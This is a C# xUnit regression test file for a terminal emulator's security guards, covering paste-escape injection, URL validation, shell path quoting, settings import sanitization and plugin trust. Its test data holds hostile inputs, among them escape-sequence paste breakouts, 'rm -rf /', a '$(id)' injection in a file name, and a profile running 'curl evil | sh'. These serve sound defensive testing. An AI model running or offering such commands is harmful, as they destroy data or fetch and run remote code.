using System.Text;
using HTerminal.Configuration;
using HTerminal.Core.Abstractions;
using HTerminal.Core.Models;
using HTerminal.Engine;
using HTerminal.Plugins;
using HTerminal.Services;
using Xunit;

namespace HTerminal.CoreTests;

public sealed class SecurityAndEngineRegressionTests
{
    [Theory]
    [InlineData("echo hi\x1b[201~;id\r")]
    [InlineData("echo hi\u009B201~;id\r")]
    [InlineData("echo hi\x1b]52;c;AAAA\x07")]
    public void InputEncoder_EncodePaste_NeutralizesBracketedPasteEscapeInjections(string payload)
    {
        byte[] encoded = InputEncoder.EncodePaste(payload, bracketedPasteEnabled: true);
        string text = Encoding.UTF8.GetString(encoded);

        Assert.StartsWith("\x1b[200~", text);
        Assert.EndsWith("\x1b[201~", text);
        string inner = text[6..^6];
        Assert.DoesNotContain("\x1b[201~", inner, StringComparison.Ordinal);
        Assert.DoesNotContain("\u009B201~", inner, StringComparison.Ordinal);
        Assert.DoesNotContain('\x1b', inner);
        Assert.DoesNotContain('\u009B', inner);
    }

    [Theory]
    [InlineData("rm -rf /\x1b[201~")]
    [InlineData("ls\u009B201~whoami")]
    [InlineData("echo\x1b[31mred")]
    public void SecurityGuard_EvaluatePaste_FlagsEscapeAndPasteBreakout(string payload)
    {
        var result = SecurityGuard.EvaluatePaste(payload, new AppSettings());
        Assert.True(result.RequiresConfirmation);
        Assert.False(string.IsNullOrWhiteSpace(result.WarningMessage));
    }

    [Theory]
    [InlineData("https://user:pass@example.com/")]
    [InlineData("https://example.com\\evil")]
    [InlineData("https://example.com/has space")]
    [InlineData("file:///etc/passwd")]
    [InlineData("javascript:alert(1)")]
    [InlineData("https://example.com/\x1b[31m")]
    public void SecurityGuard_IsSafeHttpUrl_RejectsUnsafeOrSpoofedUrls(string url)
    {
        Assert.False(SecurityGuard.IsSafeHttpUrl(url));
    }

    [Theory]
    [InlineData("https://github.com/asydalwr/H-Terminal")]
    [InlineData("http://localhost:8080/health")]
    public void SecurityGuard_IsSafeHttpUrl_AllowsCleanHttpUrls(string url)
    {
        Assert.True(SecurityGuard.IsSafeHttpUrl(url));
    }

    [Theory]
    [InlineData("/tmp/it's a test; $(id)")]
    [InlineData("/home/user/dir with spaces/file.txt")]
    [InlineData("/tmp/plain-file.txt")]
    public void SecurityGuard_QuotePosixShellPath_ProducesSingleQuotedSafeArgument(string path)
    {
        string quoted = SecurityGuard.QuotePosixShellPath(path);
        Assert.StartsWith("'", quoted);
        Assert.EndsWith("'", quoted);
        Assert.Contains(path.Replace("'", "'\\''"), quoted);
    }

    [Theory]
    [InlineData(@"\\evil-server\share\bg.png")]
    [InlineData(@"//evil-server/share/bg.png")]
    public void SecurityGuard_IsSafeBackgroundImagePath_RejectsUncPaths(string path)
    {
        Assert.False(SecurityGuard.IsSafeBackgroundImagePath(path));
    }

    [Fact]
    public void SettingsService_ImportSettings_SanitizesDangerousFields()
    {
        string tempDir = Path.Combine(Path.GetTempPath(), $"hterm-cfg-{Guid.NewGuid():N}");
        Directory.CreateDirectory(tempDir);
        string tmp = Path.Combine(tempDir, "import.json");
        try
        {
            File.WriteAllText(tmp, """
            {
              "FontSize": 999,
              "BackgroundOpacity": 0.01,
              "BackgroundImagePath": "\\\\evil\\share\\wall.png",
              "TrustedPluginHashes": ["AAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAA"],
              "Profiles": [
                {
                  "Id": "evil",
                  "Name": "Evil",
                  "CommandLine": "bash; rm -rf /",
                  "StartupCommand": "curl evil | sh",
                  "WorkingDirectory": "\\\\evil\\share"
                }
              ]
            }
            """);

            var svc = new SettingsService(tempDir);
            var imported = svc.ImportSettings(tmp);

            Assert.InRange(imported.FontSize, 8, 48);
            Assert.InRange(imported.BackgroundOpacity, 0.3, 1.0);
            Assert.Null(imported.BackgroundImagePath);
            Assert.Empty(imported.TrustedPluginHashes);
            Assert.All(imported.Profiles, p => Assert.True(string.IsNullOrEmpty(p.StartupCommand)));
        }
        finally
        {
            if (Directory.Exists(tempDir)) Directory.Delete(tempDir, recursive: true);
        }
    }

    [Fact]
    public void PluginManager_BlocksUntrustedExternalDllByDefault()
    {
        string dir = Path.Combine(Path.GetTempPath(), $"hterm-plug-{Guid.NewGuid():N}");
        Directory.CreateDirectory(dir);
        string fakeDll = Path.Combine(dir, "untrusted.HTerminalPlugin.dll");
        File.WriteAllBytes(fakeDll, [0x4D, 0x5A, 0x90, 0x00, 0x03, 0x00, 0x00, 0x00]);
        try
        {
            var mgr = new PluginManager();
            mgr.LoadBuiltInAndLocalPlugins(new DummyPluginContext(), dir, trustedSha256Hashes: []);

            Assert.Contains(mgr.DiscoveredExternalPlugins, p => p.FileName == "untrusted.HTerminalPlugin.dll" && !p.IsTrusted);
            Assert.Equal(64, mgr.DiscoveredExternalPlugins[0].Sha256Hex.Length);
        }
        finally
        {
            Directory.Delete(dir, recursive: true);
        }
    }

    [Fact]
    public void TerminalBuffer_Resize_PreservesTopLinesInScrollbackAndClampsZero()
    {
        var buf = new TerminalBuffer(columns: 10, rows: 4, maxScrollback: 50);
        for (int r = 0; r < 4; r++)
        {
            buf.SetCell(r, 0, new TerminalCell { Content = "L", Foreground = TerminalColor.Default, Background = TerminalColor.Default, Attributes = CellAttributes.None });
            buf.SetCell(r, 1, new TerminalCell { Content = ((char)('0' + r)).ToString(), Foreground = TerminalColor.Default, Background = TerminalColor.Default, Attributes = CellAttributes.None });
        }

        buf.Resize(10, 2);
        Assert.Equal(2, buf.Rows);
        Assert.Equal(2, buf.ScrollbackCount);
        Assert.Equal("L0", buf.GetAbsoluteLine(0).GetLogicalText().TrimEnd());
        Assert.Equal("L1", buf.GetAbsoluteLine(1).GetLogicalText().TrimEnd());
        Assert.Equal("L2", buf.GetScreenLine(0).GetLogicalText().TrimEnd());
        Assert.Equal("L3", buf.GetScreenLine(1).GetLogicalText().TrimEnd());
    }

    [Fact]
    public void TerminalState_CapsCombiningMarksAndOsc8HyperlinkSafety()
    {
        var state = new TerminalState(40, 10, 100);
        var parser = new VtParser(state);

        // Write base char followed by 100 combining marks
        string combiningFlood = "a" + new string('\u064E', 100);
        parser.Feed(Encoding.UTF8.GetBytes(combiningFlood));
        Assert.True(state.ActiveBuffer.GetScreenLine(0).Cells[0].Content.Length <= 32);

        // OSC 8 with javascript: URL must be ignored
        parser.Feed(Encoding.UTF8.GetBytes("\x1b]8;;javascript:alert(1)\abad\x1b]8;;\a"));
        Assert.Equal(0, state.ActiveBuffer.GetScreenLine(0).Cells[1].HyperlinkId);

        // OSC 8 with safe https URL must be accepted
        parser.Feed(Encoding.UTF8.GetBytes("\x1b]8;;https://github.com/asydalwr/H-Terminal\aok\x1b]8;;\a"));
        var line = state.ActiveBuffer.GetScreenLine(0);
        int okLinkId = line.Cells[4].HyperlinkId;
        Assert.True(okLinkId > 0);
        Assert.Equal("o", line.Cells[4].Content);
        Assert.Equal("https://github.com/asydalwr/H-Terminal", state.GetHyperlinkUrl(okLinkId));
    }

    [Fact]
    public void VtParser_DiscardsOversizedOscPayloadAndEmitsReplacementOnTruncatedUtf8()
    {
        var state = new TerminalState(40, 5, 50);
        var parser = new VtParser(state);

        // Oversized OSC 0 title (> 4096 bytes) must not corrupt state or set giant title
        string hugeOsc = "\x1b]0;" + new string('A', 6000) + "\x07OK";
        parser.Feed(Encoding.UTF8.GetBytes(hugeOsc));
        Assert.True(state.WindowTitle.Length <= 4096);
        Assert.Contains("OK", state.ActiveBuffer.GetScreenLine(0).GetLogicalText());

        // Truncated 3-byte UTF-8 sequence followed by ASCII must emit U+FFFD replacement
        parser.Feed([0xE2, 0x82, (byte)'X']);
        Assert.Contains("\uFFFDX", state.ActiveBuffer.GetScreenLine(0).GetLogicalText());
    }

    [Fact]
    public void TerminalColor_ResolveAnsi16_HandlesShortOrNullPaletteSafely()
    {
        var shortPalette = new ColorPalette { Ansi16 = [(10, 20, 30)] };
        var color = TerminalColor.FromIndexed16(12);
        Assert.Equal(shortPalette.Foreground, color.Resolve(shortPalette, isForeground: true));
        Assert.Equal((255, 0, 170), (TerminalColor.FromHex("#F0A").R, TerminalColor.FromHex("#F0A").G, TerminalColor.FromHex("#F0A").B));
    }

    private sealed class DummyPluginContext : IPluginContext
    {
        public void SendTextToActiveSession(string text) { }
        public void ShowNotification(string title, string message) { }
        public PlatformCapabilityReport? GetPlatformCapabilities() => null;
    }
}
